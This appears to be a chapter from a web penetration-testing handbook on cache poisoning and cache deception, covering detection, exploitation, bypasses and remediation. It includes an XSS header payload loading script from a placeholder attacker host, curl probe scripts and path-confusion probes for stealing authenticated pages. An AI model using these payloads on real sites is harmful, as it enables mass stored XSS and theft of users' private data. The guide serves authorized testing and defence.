# 17 — Web Cache Poisoning and Cache Deception

> **Level:** Intermediate → Research · **Impact:** Stored XSS for all users → cache-based DoS/redirect → authenticated data/PII theft via cache deception → ATO · **CWE-524 / CWE-525 / CWE-436** · **OWASP A05/A01 adjacent**

---

## TL;DR

Caches store responses and serve them to other users without hitting the origin. Two related bugs:

- **Cache poisoning** — attacker makes the cache store a malicious/corrupted response for a **legitimate URL**. This requires an **unkeyed input** (something the attacker controls that affects the response but is *not* part of the cache key), plus a cacheable response. Impact: stored XSS for every user, redirects, defacement, DoS, sometimes credential/token leakage.
- **Cache deception** — attacker tricks a victim into requesting a URL that looks like a static/cacheable asset but is actually a private authenticated page (e.g., `/account/profile.css`), and the cache stores the authenticated response. The attacker then fetches the same URL from the cache and reads the victim's data.

Minimal proof: a harmless header/param reflected in a cacheable response, or a cached response containing your own unique marker for a URL you did not request with that marker. Real impact: mass stored XSS/redirect, or PII/session/API data theft. Fix: include all response-affecting inputs in cache keys (or strip them), normalize paths/routes consistently, never cache authenticated responses, and use `Cache-Control: private/no-store` + `Vary` correctly.

> **Safety:** Poisoning shared caches can affect real users immediately. Test in labs or with strict, coordinated rules: use unique cache-buster URLs, verify cache behavior with harmless markers, never poison production URLs used by others, and clean up (purge) if authorized. Do not use for blackmail, malware, or user harm.

---

## 1. First principles

### 1.1 How caching works

```text
Client ──▶ CDN/Reverse Proxy Cache ──▶ Origin
              │ key = scheme + host + path + query (plus configured headers/cookies)
              │ caches GET/HEAD responses per cacheability rules
```

**Cache key:** the set of request attributes used to identify a stored response. Usually scheme + host + path + full query string, sometimes selected headers (`Accept-Encoding`, `Host`, `Origin` if configured). **Unkeyed inputs:** request parts not in the key (headers like `X-Forwarded-Host`, `X-Forwarded-Scheme`, custom headers, cookies, unkeyed query params or path segments depending on parser) but which **influence the response** (redirect, reflected content, scripts, etc.).

**Cacheability:** caches decide from response headers (`Cache-Control`, `Expires`, `Pragma`), status code, `Set-Cookie`, `Vary`, and cache configuration. Many CDNs cache static extensions (`.css`, `.js`, `.png`), default HTML for a short TTL, or ignore `Vary`/cookies in misconfigurations.

### 1.2 Cache poisoning vs cache deception

| Aspect | Cache poisoning | Cache deception |
|---|---|---|
| Target | Legitimate cacheable URL | Victim's private authenticated page disguised as static |
| Attacker sends | Unkeyed input that changes response | Request to victim (link/page) with deceptive path |
| Cache stores | Attacker-controlled response for a real URL | Victim-specific authenticated response under a static-looking URL |
| Attacker reads | Anyone visiting the URL gets poisoned response | Attacker requests same static-looking URL and reads victim data |
| Typical impact | Stored XSS, redirect, DoS for all users | PII/account/session data theft |

### 1.3 Why it happens

- CDN caches responses without considering headers that the origin uses (`X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Original-URL`, `X-Rewrite-URL`, `X-Host`, `Forwarded`).
- Origin reflects unkeyed input in HTML/JS/redirects (e.g., error pages, canonical links, JS config, `Location`).
- **Cache key normalization** differs from origin parsing: path `/x` vs `/x?` vs `/x/` vs `/x;` vs encoded chars. The cache may ignore or rewrite a parameter that the origin still uses (parameter cloaking, e.g., the CDN strips `utm_*` from the key while the app maps it to content, or the reverse).
- **Cache deception:** CDN caches responses for paths ending `.css`/`.js`/`.png`/`;.css`/`%2e.css` without checking the origin's route/auth decisions; origin returns private page for `/account/profile` even when path has extra suffix or `..;` (path confusion).
- `Vary` missing or wrong (e.g., not varying on `Accept-Encoding`, `Cookie`, `Origin`, `X-Requested-With`, `Accept-Language`).
- Cache keys include cookies or not inconsistently; authenticated responses cached and served to others.
- Cookies not in cache key but reflected in response (e.g., language/font/theme cookie, `utm` cookies).

---

## 2. Where it lives

| Surface | Unkeyed input / trick | Impact |
|---|---|---|
| HTML pages with reflected headers | `X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Original-URL`, `X-Rewrite-URL`, `X-Host`, `Forwarded`, `X-Forwarded-Server` | Redirect, canonical link, script src, absolute URLs → stored XSS/redirect |
| Error pages / 404 | `Host`, `X-Forwarded-*`, `X-Original-URL`, request path | Reflected path/header → XSS if cacheable |
| JS/config endpoints | `Accept-Language`, custom headers, cookies | JSONP/JS injection, config poisoning |
| Redirects | `X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Forwarded-Port` | Cache poisoned open redirect |
| Cache key normalization mismatches | Query params after `;`, `?` duplicates, encoded chars, trailing `?`, `%00`, wildcard cookies | Cache serves wrong variant |
| `Vary` gaps | Missing `Vary: Cookie`, `Vary: Origin`, `Vary: Accept-Encoding`, `Vary: X-...` | Wrong variant served; cache deception/poisoning |
| Cookie reflection | Unkeyed cookie value reflected (e.g., `lang`, `theme`, tracking) | Stored XSS only if the attacker can first set the victim's cookie (cookie tossing from a subdomain, CRLF injection, or a client-side cookie write); otherwise assess as a precondition-limited issue |
| Cache deception | `/account` + static suffix/path tricks | Authenticated page cached at static URL |
| Authenticated APIs cached | GET `/api/me`, `/api/orders` cacheable | Cross-user data leak |
| Cache + request smuggling | See [16](16-request-smuggling.md) | Poison cache with smuggled response |

---

## 3. Detection ladder

### Level 0 — Identify cache and key

- Look for cache indicators: `X-Cache: HIT/MISS`, `CF-Cache-Status`, `Age`, `X-Served-By`, `Via`, `X-Varnish`, `Server-Timing`, CDN cookies.
- Send two identical GET requests; note status/headers/body and whether second is faster/`HIT`. Use a unique cache-buster param (`?cb=$RANDOM`) when testing to avoid poisoning; then test the real URL only carefully.
- Determine cache key behavior:
  - Add a benign query param → does it create a new cache entry? (`?x=1` vs `?x=2`)
  - Test path normalization: `/path`, `/path/`, `/path?`, `/path;foo`, `/path%3f`, `//path`, encoded chars.
  - Test headers one by one (e.g., `Accept-Encoding`, `Origin`, `Cookie`, `X-Forwarded-Host`) and see whether response changes and whether `HIT` persists across values.
  - Inspect response `Vary`; remember `Vary: *` or missing `Vary` in some CDNs.

### Level 1 — Find unkeyed inputs that reflect

For each candidate header/param, send a **unique harmless marker** (e.g., `x-cache-test-7f3a`) and inspect the response for reflection or behavioral change (redirect, link, script, error).

Candidate headers (test one at a time):

```text
X-Forwarded-Host
X-Forwarded-Scheme
X-Forwarded-Port
X-Forwarded-Server
X-Forwarded-For
X-Host
X-Original-URL
X-Rewrite-URL
X-Forwarded-Prefix
X-Forwarded-Proto
Forwarded: host=...;proto=...
Host
Origin
Referer
User-Agent
Accept-Language
X-Requested-With
Cookie (selected cookies)
```

Candidate params (when query is partially keyed/unkeyed):

- Query params the app uses but the cache ignores (e.g., `utm_*`, `fbclid`, `callback`, `format`, `lang`, `sort`), duplicate params, params after `;`/`?` discrepancies, encoded delimiters, POST body parameters on a cached GET (rare: the origin must merge GET body parameters into the response), path segments.

Use a cache-buster on each test to avoid poisoning the real URL:

```http
GET /?cb=$RANDOM HTTP/1.1
Host: $TARGET
X-Forwarded-Host: x-cache-test-7f3a.$COLLAB
```

If the header appears in the response, next determine whether the response is cacheable and whether the header is **unkeyed** (two requests with different header values hit the same cache entry). Burp **Param Miner** automates discovery of unkeyed inputs (careful with requests; it tries cache-busters).

### Level 2 — Confirm cacheability and cache key behavior

For a reflected unkeyed input:

1. Send request A with unique cache-buster + header value marker A (`X-Forwarded-Host: marker-a.$COLLAB`). Confirm response contains marker A.
2. Send request B to the **same URL without cache-buster**, with header value marker B. If response contains marker A (from cache) → cache poisoning confirmed (and you just poisoned a URL — use a unique harmless URL or lab!). If B hits origin and reflects marker B, header might be keyed or cache not shared.
3. Check `Age`/HIT headers and timing to confirm the cached response.
4. Use **cache-busters** during discovery, then a **controlled test URL** (e.g., an unvisited path/param combination that you alone will request) to prove poisoning without affecting others. Some researchers only demonstrate with a lab/cache-buster and never poison real URLs.

### Level 3 — Cache deception checks

- Request `/account/profile` (authenticated) and observe `Cache-Control`/`Set-Cookie`/CDN HIT status. Then request `/account/profile.css` or `/account/profile/..%2fprofile.css` or `/account/profile;.css`, `/account/profile%3f.css`, `/account/profile%00.css`, `/account/profile/.css` etc., with your own session.
- If the response still contains your private data and CDN caches it (`X-Cache: HIT` when fetched without cookies), cache deception is likely. **Only use your own account** and don't share the cached URL.
- Variants:
  - Path parameter/appended suffix: `/account;foo=.css`, `/account/.css`, `/account%23.css`, `/account%3f.css`.
  - Normalization mismatch: `/static/..%2faccount/profile` (cache sees static prefix, origin resolves `/account/profile`), `/account/..%2fstatic/x`.
  - Cache rules matching extension vs origin routing ignoring it.
- To prove cross-user impact, use two accounts you own: request the deceptive URL while authenticated as account B, then request the same URL as account A (or logged out). If the cache returns account B's private response, the cache holds authenticated data under a static-looking URL. Do not involve other users' accounts.

### Level 4 — Advanced cache poisoning surfaces

- **Fat GET:** send a GET request with a body containing parameters the origin merges into query/body; caches key only on URL, so the response gets cached for GET without body. Test `GET /page` with `Content-Length` + body param.
- **HTTP parameter cloaking:** cache ignores part of query (e.g., after `;`, or duplicate params), origin uses it.
- **Cache key injection via headers:** `X-Forwarded-Host` used in absolute redirects/canonical URLs; `X-Forwarded-Scheme` toggling HTTP/HTTPS; `X-Original-URL`/`X-Rewrite-URL` routing.
- **Cache poisoning with `Vary` gaps:** cache misses `Vary: Cookie`/`Origin`/`Accept-Encoding`; varying response served to others.
- **Cache poisoning of CDN JS bundles:** if CDN caches responses with `X-Forwarded-Host` reflected into script source/import paths, stored XSS.
- **Cache poisoning via request smuggling:** see [16](16-request-smuggling.md) and [chains/06-request-smuggling-to-cache-poison.md](../chains/06-request-smuggling-to-cache-poison.md).
- **Cache poisoning via Host header:** [18](18-host-header-open-redirect-crlf.md).

---

## 4. Exploitation ladder

### 4.1 Minimal proof (harmless)

- Send a request with a unique benign marker in a suspected unkeyed header to a **cache-busted, non-production-sensitive URL**; show the marker reflected in a cacheable response.
- Confirm the response is stored: issue a second request to the same URL without the header (from a clean client/no cookies) and show the marker is still present via cache (`Age`/`HIT`).
- Clean up: purge cache if authorized or use a unique URL nobody else will hit. Do not use XSS/redirect payloads for the first proof.

### 4.2 Stored XSS via cache poisoning

Typical vector: `X-Forwarded-Host` reflected into a script `src`, `<link>`, canonical, or JSON config in a cacheable page.

1. Discover unkeyed header `X-Forwarded-Host` reflected in a cacheable HTML/JS response.
2. Craft header value pointing to `$ATTACKER` or a payload (context-dependent):
   - Script src: `X-Forwarded-Host: $ATTACKER` where page builds `https://<host>/static/app.js` → loads attacker JS.
   - HTML reflection: if header is reflected unescaped in body/attribute, direct XSS payload (rare; usually URL contexts).
3. Request the target URL with the poison header from the test cache-buster path; wait for cache HIT on subsequent requests.
4. Impact: any user visiting the legitimate URL receives the poisoned response and runs attacker script (same-origin) → session/CSRF/ATO ([chains/02-xss-to-account-takeover.md](../chains/02-xss-to-account-takeover.md)).
5. **Only demonstrate in labs or coordinated scope**; never poison a URL real users visit.

### 4.3 Cache-poisoned redirect / OAuth token theft

- If origin builds redirects from `X-Forwarded-Host`/`X-Forwarded-Scheme`/`Host`, poison a cached redirect endpoint (`/login`, `/logout`, `/redirect`, short links) to point to `$ATTACKER`.
- Chain with OAuth: poison the redirect after authorization/callback to leak authorization codes/tokens ([14](14-auth-session-jwt-oauth-saml.md)).
- Or use cached open redirect for phishing/malware distribution; report as high if cached for all users.

### 4.4 Cache-based DoS / defacement

- Poison a widely used JS/CSS/HTML response with error content, long `Cache-Control`, or redirect; affects all users until cache expiry. Do **not** demonstrate on production; report as risk if an unkeyed input can corrupt a shared resource. Use lab only.

### 4.5 Cache deception → PII/ATO

1. Victim (or your second test account) visits a URL like `https://$TARGET/account/profile.css` or a path that the origin resolves to the private profile page.
2. CDN caches the authenticated HTML under that URL (because `.css` is treated as static/cacheable and `Cache-Control: private`/`Set-Cookie` ignored or cache configured to cache it).
3. Attacker requests the same URL without auth (or with own session) → cache serves the victim's authenticated response → PII, API keys, tokens.
4. Chains: profile data → password-reset/security-question hints; session, CSRF, or API tokens when present in the HTML; cached admin page → admin actions performed with a victim admin's session.
5. Use only accounts you own; document the exact cache headers, path confusion, and cross-account read (account B data returned to account A/anon).

### 4.6 Web cache deception variants

- **Path confusion:** `/account/profile.css` where framework ignores extension; `/account/profile;.css`; `/account/profile%23.css`; `/account/profile%3f.css`; `/account/profile/.css`; `/account/profile%00.css`; `/account/profile.json`; `/account/profile/..;/profile.css`.
- **Normalization mismatch:** `/static/..%2faccount/profile` (cache sees `/static/` prefix, origin normalizes to `/account/profile`); double-encoded, semicolon, case, trailing dot.
- **Cache rules by extension/directory:** CDN caches `.css`, `.js`, `.jpg`, `/static/*`, `/assets/*`; origin serves authenticated page for those paths due to catch-all routes/SPA fallback.
- **Third-party cache deception:** cache for API subdomains/JSON endpoints; authenticated API responses cached by URL path suffix (e.g., `/api/me.json`).
- **Cookies not in key:** if cache ignores `Cookie`, private pages could be cached for everyone. Test with two accounts you own.

---

## 5. Payloads and contexts

Copy-ready header list: [payloads/header-cache-smuggling.md](../payloads/header-cache-smuggling.md).

### 5.1 Discovery headers (send one at a time with a cache-buster)

```http
X-Forwarded-Host: cache7f3a.$COLLAB
X-Forwarded-Scheme: nothttps
X-Forwarded-Proto: http
X-Forwarded-Port: 443
X-Forwarded-Server: cache7f3a.$COLLAB
X-Forwarded-For: 127.0.0.1
X-Host: cache7f3a.$COLLAB
X-Original-URL: /cache7f3a
X-Rewrite-URL: /cache7f3a
X-Forwarded-Prefix: /cache7f3a
Forwarded: host=cache7f3a.$COLLAB;proto=http
```

### 5.2 Cache-buster and verification pattern

```bash
# Discovery (unique URL; do not poison general URLs)
curl -sk -D - "https://$TARGET/?cb=$RANDOM" \
  -H "X-Forwarded-Host: cache7f3a.$COLLAB" -o resp1.html
# Check resp1.html for cache7f3a; then check headers for X-Cache/Age
# Verification on a controlled URL (lab/coordinated scope only)
curl -sk -D - "https://$TARGET/lab-cache-test-7f3a" -H "X-Forwarded-Host: $ATTACKER" -o /dev/null
curl -sk -D - "https://$TARGET/lab-cache-test-7f3a" -o resp2.html   # second request: look for attacker marker
```

### 5.3 XSS/redirect contexts (lab/authorized only)

```text
X-Forwarded-Host: $ATTACKER
X-Forwarded-Host: $ATTACKER"><script src=//$ATTACKER/x.js></script>
X-Forwarded-Scheme: http
X-Forwarded-Host: $ATTACKER
```

Use only when the header lands in a usable context and cache is verified; prefer a benign marker/callback for proof.

### 5.4 Cache deception path probes (use your own account)

```text
/account/profile.css
/account/profile.js
/account/profile.png
/account/profile;.css
/account/profile/..;/profile.css
/account/profile%23.css
/account/profile%3f.css
/account/profile/.css
/account/profile%00.css
/account/profile.json
/static/..%2faccount/profile
/static/..;/account/profile
```

Adjust names to actual authenticated routes discovered during recon.

---

## 6. Bypass / variation matrix

| Defense / behavior | What it blocks | Bypass idea | Example |
|---|---|---|---|
| Cache key includes common headers | Reflection via headers | Find **unkeyed** headers (Param Miner), cookies, path segments, params after `;`, duplicates | `X-Forwarded-Host`, `X-Original-URL` |
| `Cache-Control: private/no-store` | Caching auth pages | Misconfigured CDN ignores headers for static extensions; headers overridden by edge rules | `.css` suffix cache deception |
| `Vary: *` / `Vary` correct | Cache poisoning variants | If `Vary` missing or not honored by CDN; test `Accept-Encoding`, `Cookie`, `Origin` | Missing `Vary: Cookie` |
| Cache-buster params keyed | Simple poisoning | Use path/header inputs; unkeyed fragment/headers; cache rules that ignore certain params (`utm_*`, `fbclid`) | Header-based poisoning |
| Static-extension caching only | Caching HTML with unkeyed inputs | Find static-looking URLs generated dynamically (JS bundles with query params/config) or cache deception | `/app.js?cb=` or `/account.css` |
| Route normalization by origin | Path confusion/deception | Semicolon, encoded slash, trailing dot, double encoding, framework catch-all routes | `/account;.css`, `/static/..%2faccount` |
| CDN strips `X-Forwarded-*` | Header poisoning | Alternate headers, duplicate headers, case variants, `Forwarded`, `X-Original-URL` | Test all discovery headers |
| Cache key normalizes query order/encoding | Parameter cloaking | Encoded delimiters, duplicate params, `;` separators, cache ignoring part of URL | `?a=1;b=2` / encoded `?` |
| Cache purge/expiry short | Persistent poisoning | Still exploitable during TTL; consider chain timing, cache-buster uniqueness, high-traffic URL | Report with TTL evidence |
| Cache partitioned by cookie | Cross-user caching | Cache deception uses **unauthenticated/static** cache key; test whether CDN caches when cookies present or not | `/account.css` |
| WAF blocking payload | Direct XSS via cache | Use redirect/header injection/benign context, encoding, different unkeyed header | Header values URL-encoded |

---

## 7. Edge cases and research notes

- **Cache key normalization** differs across CDNs (Cloudflare, Fastly, Akamai, CloudFront, Varnish, nginx). Path normalization, encoded chars, query ordering, and header selectivity vary; test the specific cache in scope.
- **Fat GET:** Some origins parse GET bodies; caches don't include body in key. If the app accepts parameters in GET body and reflects them, the poisoned response can be cached under the URL. Test carefully with unique URLs.
- **HTTP/2 and pseudo-headers:** cache keys may ignore certain parts; H2→H1 normalization can create unkeyed inputs ([16](16-request-smuggling.md)).
- **Multiple caches / tiers:** CDN + reverse proxy + app cache (Redis/Varnish). Poisoning one layer or mismatched keys between tiers can produce different results per user/region.
- **Cache deception vs. browser cache:** browser caching private pages (no `Cache-Control: private`) can leak on shared devices, but server/CDN deception is the main attack. Also "cache deception via browser cache" using `Cache-Control` on responses.
- **Vary on cookies:** some caches ignore `Vary: Cookie` or do not cache responses when cookies are present; check whether authenticated pages are cached at all. If cookies prevent generic caching, cache deception can still work when the victim's request carries cookies but a static-extension rule caches the response regardless of cookies or `Vary`; confirm with your own accounts.
- **Pre-account takeover via cache:** cached “email verification pending” pages or password reset responses can leak tokens if cacheable.
- **Ethics/scope:** cache poisoning affects everyone using the cache; many bug bounty programs require you to use a unique cache-buster URL or coordinate before testing, and forbid poisoning real pages with XSS/redirects. Always follow program rules; default to lab reproduction.

---

## 8. Chains

| Primitive | Next link | Impact |
|---|---|---|
| Unkeyed header reflection in cacheable HTML | Stored XSS for all visitors | Mass ATO, worming, credential theft ([chains/02-xss-to-account-takeover.md](../chains/02-xss-to-account-takeover.md)) |
| Cached redirect poisoning | Open redirect cached for all users | Phishing, OAuth code/token theft ([14](14-auth-session-jwt-oauth-saml.md)) |
| Cache deception on authenticated page | Cached PII/session data | Account takeover, data breach |
| Request smuggling + cache | Poisoned next response stored | Stored XSS/redirect at scale ([chains/06-request-smuggling-to-cache-poison.md](../chains/06-request-smuggling-to-cache-poison.md)) |
| Cache deception + API tokens | Read API keys/session tokens | API access, lateral movement |
| Cache poisoning of JS bundle | Persistent malicious JS for all users | Supply-chain-like impact on the site |
| Cache DoS (lab/risk only) | Corrupt cache for key asset | Service disruption (never demo on production) |

Related: [16 Request smuggling](16-request-smuggling.md), [18 Host header/redirect/CRLF](18-host-header-open-redirect-crlf.md), [03 XSS](03-xss.md), [05 CORS](05-cors.md).

---

## 9. Real-world patterns

1. **Unkeyed headers** (`X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Original-URL`, `X-Rewrite-URL`, `X-Host`) are repeatedly found reflected in redirects, canonical tags, and JS config on cacheable pages. Param Miner + manual context analysis is the standard approach.
2. **Cache deception via static extensions** (`.css`, `.js`, `.png`, `;.css`, `%23.css`) has affected major sites; the root cause is inconsistent routing/normalization between CDN cache rules and origin frameworks, plus caching responses with `Set-Cookie`/`Cache-Control: private`.
3. **CDN caching of authenticated pages** due to misconfigured cache rules (`Vary` missing, cookies ignored, `Cache-Control` overridden) can expose PII to anyone who requests the URL. Test with two own accounts.
4. **Cache poisoning as stored XSS** is high-impact because it requires no victim interaction beyond visiting the legitimate site URL; bug bounty programs often pay critical if you show mass impact (coordinated).
5. **Fat GET and parameter cloaking** exploit gaps between URL parsing in cache and origin; test parameters after `;`, encoded delimiters, duplicate keys, body params on GET.
6. **Cache poisoning chained with request smuggling** can amplify a smuggling primitive into persistent, mass-impact stored XSS/redirect; see [chains/06-request-smuggling-to-cache-poison.md](../chains/06-request-smuggling-to-cache-poison.md).
7. **Framework defaults** (Next.js/Remix/SPA catch-all routing) make `/account.css` resolve to the app shell or private page while CDNs see a static asset — a common cache-deception condition.

---

## 10. Tooling

- **Burp Suite** + **Param Miner** (unkeyed input discovery, cache poisoning checks) + **Repeater** + **Collaborator** for callbacks.
- **Web Cache Vulnerability Scanner** (`wcvs`), **cache-poisoning** scripts, **Nuclei** cache templates (heuristic; manually verify cacheability/unkeyedness; avoid harming users).
- **curl** for cache-key/header probes.
- Browser devtools / `webcache` insights; check `Age`, `X-Cache`, `CF-Cache-Status`, `X-Served-By`, `Via`.
- **Local labs:** PortSwigger Web Security Academy cache poisoning and cache deception labs; set up Varnish/nginx/CloudFront-like caching in Docker to understand keys and rules.
- **Documentation:** CDN cache key/normalization docs (Cloudflare, Fastly, CloudFront, Akamai, Varnish, nginx `proxy_cache_key`).

### Example manual probe loop

```bash
for h in "X-Forwarded-Host" "X-Forwarded-Scheme" "X-Original-URL" "X-Rewrite-URL" "X-Host" "X-Forwarded-Server"; do
  cb=$(date +%s%N)
  echo "== $h"
  curl -sk -D - -o /tmp/cache_$h.html "https://$TARGET/?cb=$cb" \
    -H "$h: cache7f3a" | grep -iE 'HTTP/|cache|age|vary|location'
  grep -o 'cache7f3a' /tmp/cache_$h.html | head -1
done
```

(Keep requests minimal and authorized; avoid real URLs with harmful header values.)

---

## 11. Remediation

### Primary

1. **Include every response-affecting input in the cache key, or don't use it in responses.** Most importantly, do not reflect arbitrary headers (`X-Forwarded-Host`, `X-Forwarded-Scheme`, `X-Original-URL`, etc.) unless they are validated and keyed. Configure CDN cache keys to include relevant headers/params/cookies, or strip untrusted headers at the edge.
2. **Canonicalize/validate Host and forwarded headers**; never build absolute URLs/redirects/script sources from untrusted headers. Use server-configured canonical origin and exact allowlists ([18](18-host-header-open-redirect-crlf.md)).
3. **Never cache authenticated/private responses.** Send `Cache-Control: private, no-store` (or appropriate directives) for pages/APIs that depend on session/auth; verify CDN rules honor them. Avoid caching responses with `Set-Cookie` or user-specific content; use `Vary: Cookie` if caching is unavoidable (plus `Vary: Origin`, `Accept-Encoding`, etc. as required).
4. **Fix cache deception with consistent routing and path normalization.** Cache only genuinely static files/directories based on canonical paths; reject/ignore extra suffixes and path tricks; do not let SPA/catch-all routes serve private HTML under static-looking extensions/paths. Ensure CDN and origin normalize paths identically; enforce auth before caching decisions; don't cache based solely on file extension for dynamic apps.
5. **Set `Vary` correctly** (`Accept-Encoding`, `Origin` when CORS reflection, `Cookie` if applicable, language/Accept headers when response depends on them) and verify CDN honors it.

### Defense in depth

- Use **cache-busting keys** for sensitive pages or `Cache-Control: no-store` for API responses; partition cache by auth/cookies where supported.
- Avoid reflecting request paths/headers in errors/404s; encode output; strip headers that origin doesn't need.
- Edge hardening: normalize paths (reject encoded slashes/dots/semicolons where not meaningful), reject ambiguous query separators; use strict cache rules by content-type and route, not filename alone.
- Monitor cache hit ratio anomalies, unexpected `Set-Cookie` in cached responses, and suspicious header usage at origin; log which headers influenced responses.
- Test cache behavior in CI: send requests with varied unkeyed headers and assert response doesn't change; test cache deception paths with auth and assert `no-store`/not cached; verify `Vary`.
- Cache poisoning/deception are recurring; periodic manual tests with Param Miner on authorized scopes are more effective than one-off scans.

---

## 12. Checklist

- [ ] Identified cache layer(s), cache indicators, cache keys, TTLs, and `Vary` behavior
- [ ] Found response-affecting headers/params/cookies; tested unkeyed candidates one at a time with cache-busters
- [ ] Confirmed cacheability and key behavior with harmless unique markers; never poisoned real URLs with harmful payloads
- [ ] Tested redirect/canonical/script-src reflections; tested XSS/redirect only in labs/coordinated scope
- [ ] Tested fat GET, parameter cloaking, duplicate params, path normalization, `Vary` gaps
- [ ] Tested cache deception: static suffix/path confusion (%2f, ;, %23, %3f, %00, trailing dot) using own accounts
- [ ] Verified cross-user/private data access only with own two test accounts; redacted
- [ ] Checked cache behavior for authenticated API endpoints and `Set-Cookie` responses
- [ ] Did not run cache-poison DoS or affect other users; cleanup/purge where authorized
- [ ] Report includes cache key analysis, raw request/response, cache HIT evidence, impact, and exact fix (key/Vary/no-store/routing normalization)

---

## 13. Labs and references

- **PortSwigger Web Security Academy** — Web cache poisoning labs (unkeyed header, unkeyed query parameter, unkeyed cookie, parameter cloaking, fat GET, cache key normalization, Vary gaps) and Web cache deception labs (path confusion, extension, etc.).
- **PortSwigger Research (James Kettle):**
  - "Practical Web Cache Poisoning" (2018)
  - "Web Cache Entanglement: Novel Pathways to Poisoning" (2020)
  - "Breaking the Web Cache Deception" / "Gotta Cache 'em all" (2024 research on cache deception/normalization)
  - "HTTP Desync Attacks" / "Browser-Powered Desync Attacks" for smuggling+cache chains
- **Param Miner** (Burp extension) documentation; **Web Cache Vulnerability Scanner (wcvs)**.
- OWASP WSTG-CONF / cache-related guidance, CWE-524/CWE-525.
- CDN cache documentation (Cloudflare, Fastly, CloudFront, Akamai, Varnish, nginx `proxy_cache_key`, `proxy_cache_valid`, `Vary`).

**Next:** [18 Host header, open redirect, CRLF](18-host-header-open-redirect-crlf.md) · [Chains: smuggling → cache poison](../chains/06-request-smuggling-to-cache-poison.md) · [Payload card: header/cache/smuggling](../payloads/header-cache-smuggling.md) · [16 Request smuggling](16-request-smuggling.md)
